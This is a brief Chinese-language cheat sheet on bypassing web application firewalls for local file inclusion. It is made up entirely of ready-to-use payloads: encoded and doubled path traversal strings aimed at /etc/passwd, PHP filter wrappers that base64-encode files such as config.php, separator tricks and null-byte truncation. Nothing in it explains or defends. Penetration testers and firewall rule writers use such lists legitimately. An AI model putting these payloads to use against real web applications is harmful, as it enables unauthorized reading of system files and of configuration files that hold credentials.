# LFI WAF绕过

## 路径绕过

```text
....//....//....//etc/passwd
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252f..%252fetc/passwd
```

## 伪协议

```text
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/zlib.deflate/convert.base64-encode/resource=config.php
```

## 编码绕过

```text
..//..//..//etc/passwd
..\/..\/..\/etc/passwd
.../.../.../etc/passwd
```

## 空字节

```text
/etc/passwd%00.jpg
/etc/passwd\0.jpg
```
